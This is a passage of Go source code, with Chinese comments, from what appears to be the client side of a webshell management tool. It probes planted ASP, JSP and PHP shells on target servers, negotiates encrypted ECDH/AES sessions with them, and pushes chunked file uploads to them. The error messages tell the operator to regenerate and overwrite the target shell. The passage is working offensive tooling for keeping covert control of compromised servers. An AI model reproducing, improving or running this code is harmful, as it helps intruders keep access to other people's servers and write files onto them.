			c.setCurve(key, CurveX25519)
		} else if strings.Contains(body, "CURVE=secp256r1") {
			c.setCurve(key, CurveP256)
		}
		// JScript 壳可以用表单字段传帧（ASP 原生解析，省掉逐字节读 body）。
		jscript := strings.Contains(body, "ENGINE=JScript")
		multi := strings.Contains(body, "SESSIONS=multi")
		bulk := strings.Contains(body, "BULK=asp1")
		rawUp := strings.Contains(body, "UPLOAD=raw1")
		rawBulk := strings.Contains(body, "UPLOAD=raw2")
		rawBulk3 := strings.Contains(body, "UPLOAD=raw3")
		rawBulk4 := strings.Contains(body, "UPLOAD=raw4")
		keyLen := SymmKeyLen
		if v := diagValue(body, "AES_KEY_LEN="); v == "16" {
			keyLen = SymmKeyLen128
		} else if v == "32" {
			keyLen = SymmKeyLen
		}
		c.mu.Lock()
		if c.keyLens == nil {
			c.keyLens = map[string]int{}
		}
		c.jsShells[key] = jscript
		c.multiSess[key] = multi
		c.bulk[key] = bulk
		c.rawUpload[key] = rawUp
		c.rawBulk[key] = rawBulk
		c.rawBulk3[key] = rawBulk3
		c.rawBulk4[key] = rawBulk4
		c.keyLens[key] = keyLen
		c.mu.Unlock()
	} else {
		// 自检本身也被 502/网关拦截时不要逐行打印错误页；握手会照常进行并给出真正的失败原因。
		// 但仍继续检查响应体中的模板错误标记（BAD_HMAC_KEY 等可能以 500 返回）。
		c.log.Debug("ECDH 服务端自检 HTTP 失败", "url", req.URL, "status", resp.Status,
			"bodyLen", len(resp.Raw), "error", extractASPNetError(body), "err", resp.Error)
	}
	if resp.Error != "" {
		c.log.Info("diag ?aspdbg=1 探测失败（继续握手）", "err", resp.Error)
		return nil
	}
	if strings.Contains(body, "ENGINE=defineClass") {
		if strings.Contains(body, "GCM_SELFTEST=no") {
			c.resetDiag(key)
			// 旧模板没有 AES_KEY_LEN/AES128_MODE 行，Java 6 上不会回退 AES-128；
			// 此时换 JCE/升级 Java 都没用，必须重新生成并覆盖目标 shell。
			if !strings.Contains(body, "AES_KEY_LEN=") {
				return fmt.Errorf("目标 JSP 是旧版 ECDH 模板（自检无 AES_KEY_LEN/AES128_MODE，Java 6 无 AES-128 回退）："+
					"请用当前版本重新生成 JSP 并覆盖目标 shell（JAVA_VERSION=%s, AES256_MODE=%s, GCM_NIST_VECTOR=%s）",
					diagValue(body, "JAVA_VERSION="), diagValue(body, "AES256_MODE="), diagValue(body, "GCM_NIST_VECTOR="))
			}
			return fmt.Errorf("JSP Tomcat JVM 的 AES-GCM 自检失败（JAVA_VERSION=%s, AES256_MODE=%s, AES_KEY_LEN=%s）："+
				"请升级到 Java 8u161+/JDK 11+，或安装 Unlimited Strength JCE policy",
				diagValue(body, "JAVA_VERSION="), diagValue(body, "AES256_MODE="), diagValue(body, "AES_KEY_LEN="))
		}
		if strings.Contains(body, "AES256_MODE=unavailable") && !strings.Contains(body, "AES_KEY_LEN=16") {
			c.resetDiag(key)
			return fmt.Errorf("JSP Tomcat JVM 不支持 AES-256-GCM 且未声明 AES-128 回退（JAVA_VERSION=%s, AES256_MODE=%s）："+
				"请用新版生成器重新生成 ECDH shell（支持 AES-128 回退），或安装 Unlimited Strength JCE policy",
				diagValue(body, "JAVA_VERSION="), diagValue(body, "AES256_MODE="))
		}
	}
	if strings.Contains(body, "ASPARTAME_ECDH_MISSING_EXT") || strings.Contains(body, "BAD_HMAC_KEY") {
		return fmt.Errorf("服务端 shell 自检失败: %s", Preview(body, 300))
	}
	return nil
}

// keyLenFor 返回该目标自检声明的会话密钥长度；未探测到或旧壳按 AES-256。
func (c *Client) keyLenFor(req Request) int {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.keyLens[c.baseKey(req)] == SymmKeyLen128 {
		return SymmKeyLen128
	}
	return SymmKeyLen
}

// resetDiag 清掉自检缓存，让换 shell 后能立即重新探测（例如 Java 6 换到 AES-128 版本）。
func (c *Client) resetDiag(key string) {
	c.mu.Lock()
	delete(c.diagDone, key)
	delete(c.keyLens, key)
	c.mu.Unlock()
}

// useXOR 返回该目标是否应使用 HMAC-XOR（自检报告 CIPHER=xor）。
func (c *Client) useXOR(key string) bool {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.xorModes[key]
}

// curveFor 返回该目标已知的握手曲线（自检 CURVE= 或上次回退结果）。
func (c *Client) curveFor(req Request) (Curve, bool) {
	c.mu.Lock()
	defer c.mu.Unlock()
	cur, ok := c.curves[c.baseKey(req)]
	return cur, ok
}

func (c *Client) setCurve(key string, curve Curve) {
	c.mu.Lock()
	c.curves[key] = curve
	c.mu.Unlock()
}

// MultiSess 返回目标壳是否支持多会话（并行 lane）。未自检过时先跑一次自检；
// 自检失败按“不支持”处理，调用方回退到串行上传（安全但慢）。
func (c *Client) MultiSess(ctx context.Context, req Request) bool {
	key := c.baseKey(req)
	c.mu.Lock()
	_, known := c.jsShells[key]
	multi := c.multiSess[key]
	c.mu.Unlock()
	if known {
		return multi
	}
	if err := c.runDiagOnce(ctx, req); err != nil {
		return false
	}
	c.mu.Lock()
	multi = c.multiSess[key]
	c.mu.Unlock()
	return multi
}

// BulkUpload 返回目标壳是否支持原生 bulk 上传（U0 注册 + AES-CBC POST）。
func (c *Client) BulkUpload(ctx context.Context, req Request) bool {
	key := c.baseKey(req)
	c.mu.Lock()
	_, known := c.jsShells[key]
	bulk := c.bulk[key]
	c.mu.Unlock()
	if known {
		return bulk
	}
	if err := c.runDiagOnce(ctx, req); err != nil {
		return false
	}
	c.mu.Lock()
	bulk = c.bulk[key]
	c.mu.Unlock()
	return bulk
}

// RawUpload 返回目标壳是否支持 U1 原生上传帧（ASPX ECDH 新壳）。
// U1 帧把文件字节直接封进加密帧，壳端只做 base64 解码 + 落盘，不编译 C# 源码，
// 大块上传因此不再受 CSharpCodeProvider 编译耗时拖累。
func (c *Client) RawUpload(ctx context.Context, req Request) bool {
	key := c.baseKey(req)
	c.mu.Lock()
	_, known := c.jsShells[key]
	raw := c.rawUpload[key]
	c.mu.Unlock()
	if known {
		return raw
	}
	if err := c.runDiagOnce(ctx, req); err != nil {
		return false
	}
	c.mu.Lock()
	raw = c.rawUpload[key]
	c.mu.Unlock()
	return raw
}

// RawBulkUpload 返回目标壳是否支持 U2 原生分块通道（原始 AES-CBC+HMAC POST）。
func (c *Client) RawBulkUpload(ctx context.Context, req Request) bool {
	key := c.baseKey(req)
	c.mu.Lock()
	_, known := c.jsShells[key]
	raw := c.rawBulk[key]
	c.mu.Unlock()
	if known {
		return raw
	}
	if err := c.runDiagOnce(ctx, req); err != nil {
		return false
	}
	c.mu.Lock()
	raw = c.rawBulk[key]
	c.mu.Unlock()
	return raw
}

// RawBulkClose 返回目标壳是否支持 U3 收尾帧（块间保持 FileStream 打开，
// 合并前必须显式关闭）。未自检过时先跑一次自检。
func (c *Client) RawBulkClose(ctx context.Context, req Request) bool {
	key := c.baseKey(req)
	c.mu.Lock()
	_, known := c.jsShells[key]
	v := c.rawBulk3[key]
	c.mu.Unlock()
	if known {
		return v
	}
	if err := c.runDiagOnce(ctx, req); err != nil {
		return false
	}
	c.mu.Lock()
	v = c.rawBulk3[key]
	c.mu.Unlock()
	return v
}

// RawBulk4 返回目标壳是否支持 U4 随机偏移直写（单文件多 lane 并行）。
func (c *Client) RawBulk4(ctx context.Context, req Request) bool {
	key := c.baseKey(req)
	c.mu.Lock()
	_, known := c.jsShells[key]
	raw := c.rawBulk4[key]
	c.mu.Unlock()
	if known {
		return raw
	}
	if err := c.runDiagOnce(ctx, req); err != nil {
		return false
	}
	c.mu.Lock()
	raw = c.rawBulk4[key]
	c.mu.Unlock()
	return raw
}

// RawBulkPost 发送一个 U2 分块：body 为原始密文，token 与目标偏移在 query 里。
// offset>=0 时壳端会校验当前文件长度等于 offset 才追加（分块重试/断点续传安全）。
// 不走 ECDH 会话、不占用命令锁，可与其他命令并发。
func (c *Client) RawBulkPost(ctx context.Context, req Request, token string, offset int64, body []byte, timeout time.Duration) (string, error) {
	if timeout <= 0 {
		timeout = httpx.DefaultTimeout
	}
	u := req.URL
	sep := "?"
	if strings.Contains(u, "?") {
		sep = "&"
	}
	u += sep + "u=" + url.QueryEscape(token)
	if offset >= 0 {
		u += "&o=" + strconv.FormatInt(offset, 10)
	}
	resp := c.http.PostRawBytes(ctx, u, body, "application/octet-stream", httpx.Options{
		Headers:     postHeaders(req),
		Proxy:       req.Proxy,
		ReadTimeout: timeout,
	})
	if resp.Error != "" {
		return "", errors.New(resp.Error)
	}
	if !resp.OK() {
		return "", fmt.Errorf("upload HTTP %d: %s", resp.Status, Preview(resp.Body, 200))
	}
	return strings.TrimSpace(resp.Body), nil
}

// BulkPost 发送一个原生 bulk 分块：query 带 token/part/iv，body 为原始 AES-CBC 密文。
func (c *Client) BulkPost(ctx context.Context, req Request, query map[string]string, body []byte, contentType string, timeout time.Duration) (string, error) {
	if timeout <= 0 {
		timeout = httpx.DefaultTimeout
	}
	u := req.URL
	q := url.Values{}
	for k, v := range query {
		q.Set(k, v)
	}
	if strings.Contains(u, "?") {
		u += "&" + q.Encode()
	} else {
		u += "?" + q.Encode()
	}
	if contentType == "" {
		contentType = "application/octet-stream"
	}
	resp := c.http.PostRawBytes(ctx, u, body, contentType, httpx.Options{
		Headers:     postHeaders(req),
		Proxy:       req.Proxy,
		ReadTimeout: timeout,
	})
	if resp.Error != "" {
		return "", errors.New(resp.Error)
	}
	if !resp.OK() {
		return "", fmt.Errorf("bulk HTTP %d: %s", resp.Status, Preview(resp.Body, 200))
	}
	return strings.TrimSpace(resp.Body), nil
}

// curveCandidates 决定握手曲线尝试顺序：已知的优先；未知时 ASP/PHP 先试 X25519，
// 旧壳会以 404 提示，再回退 P-256。两种曲线互为兜底，所以原地换壳（旧壳
// 换成新壳、或缓存的自检还是上一版）时最多多花一个请求就能自愈。
func (c *Client) curveCandidates(req Request) []Curve {
	asp := strings.EqualFold(req.Language, "ASP") || strings.EqualFold(req.Language, "PHP")
	cur, known := c.curveFor(req)
	if !known {
		if asp {
			return []Curve{CurveX25519, CurveP256}
		}
		return []Curve{CurveP256}
	}
	if !asp {
		return []Curve{cur}
	}
	if cur == CurveX25519 {
		return []Curve{CurveX25519, CurveP256}
	}
	return []Curve{CurveP256, CurveX25519}
}

func diagValue(body, prefix string) string {
	for _, line := range strings.Split(body, "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, prefix) {
			return strings.TrimPrefix(line, prefix)
		}
	}
	return "unknown"
}

// explainServerError 把服务端模板里明确定义的错误正文翻成可操作的提示（对等 Java）。
func explainServerError(resp *httpx.Response) string {
	body := strings.TrimSpace(resp.Body)
	switch {
	case resp.Status == 409:
		return "服务端拒绝重复 nonce(409)：随机 nonce 碰撞或同一帧被重发，换 nonce 重试即可（不重握手）。"
	case resp.Status == 440 && body == "":
		return "会话已过期(440)：服务端没有这个 sid 的记录 —— 会话目录不可写 / 请求被分到别的后端 / " +
			"超过 TTL(300s) / 超过复用上限(64 次) / 对端是单次会话老 shell。"
	case strings.Contains(body, "ASPARTAME_ECDH_MISSING_EXT"):
		return "服务端 PHP 缺少扩展: " + Preview(body, 300)
	case strings.Contains(body, "BAD_HMAC_KEY"):
		return "服务端拒绝 HMAC 密钥(500 BAD_HMAC_KEY)：shell 里嵌入的 key 不是合法的 32 字节 base64。" +
			"请用「生成 Webshell」重新生成 shell，并把同一把 key 粘进卡片的 ECDH HMAC key。"
	case strings.Contains(body, "session expired"):
		return "会话已过期(440)：服务端没有这个 sid 的记录 —— 会话目录不可写 / 请求被分到别的后端 / 超过 TTL。"
	case strings.Contains(body, "decrypt failed") || strings.Contains(body, "BAD_CMD_BODY") ||
		strings.Contains(body, "BAD_SID"):
		return "服务端无法解析命令帧(" + body + ")：会话不匹配，或客户端/服务端协议版本不一致。"
	case strings.Contains(body, "BAD_BODY") || strings.Contains(body, "BAD_CLIENT_PUB"):
		return "服务端拒绝请求体(" + body + ")：客户端与服务端协议版本不一致，请重新部署该 shell。"
	case strings.HasPrefix(body, "ERR:"):
		return "服务端异常: " + Preview(body, 300)
	case resp.Status == 0:
		return resp.Error
	case body == "":
		return fmt.Sprintf("HTTP %d（空响应体）", resp.Status)
	default:
		if y := extractASPNetError(body); y != "" {
			return fmt.Sprintf("HTTP %d，目标端编译/运行错误: %s", resp.Status, y)
		}
		return fmt.Sprintf("HTTP %d，服务端返回: %s", resp.Status, Preview(body, 300))
	}
}

// errLogBody 错误日志用的响应体预览：IIS 黄页优先给出提取后的编译器/运行时错误。
func errLogBody(resp *httpx.Response) string {
	if y := extractASPNetError(string(resp.Raw)); y != "" {
		return y
	}
	return resp.BodyPreview(300)
}

// extractASPNetError 从 IIS 黄页（编译错误/运行时错误）里提取编译器错误信息，
// 避免只看到 40KB HTML 的前 300 字节（全是 <!DOCTYPE html>）。
func extractASPNetError(body string) string {
	if !strings.Contains(body, "<title>") ||
		(!strings.Contains(body, "编译错误") && !strings.Contains(body, "运行时错误") && !strings.Contains(body, "Server Error")) {
		return ""
	}
	t := body
	for _, tag := range []string{"style", "script"} {
		for {
			lower := strings.ToLower(t)
			i := strings.Index(lower, "<"+tag)
			if i < 0 {
				break
			}
			j := strings.Index(lower[i:], "</"+tag+">")
			if j < 0 {
				t = t[:i]
				break
			}
			t = t[:i] + t[i+j+len(tag)+3:]
		}
	}
	var b strings.Builder
	inTag := false
	for _, r := range t {
		switch {
		case r == '<':
			inTag = true
		case r == '>':
			inTag = false
		case !inTag:
			b.WriteRune(r)
		}
	}
	text := strings.Join(strings.Fields(b.String()), " ")
	for _, marker := range []string{"编译器错误消息", "异常详细信息", "分析器错误消息", "源错误"} {
		if idx := strings.Index(text, marker); idx >= 0 {
			text = text[idx:]
			break
		}
	}
	if len(text) > 900 {
		text = text[:900] + "…"
	}
	return text
}
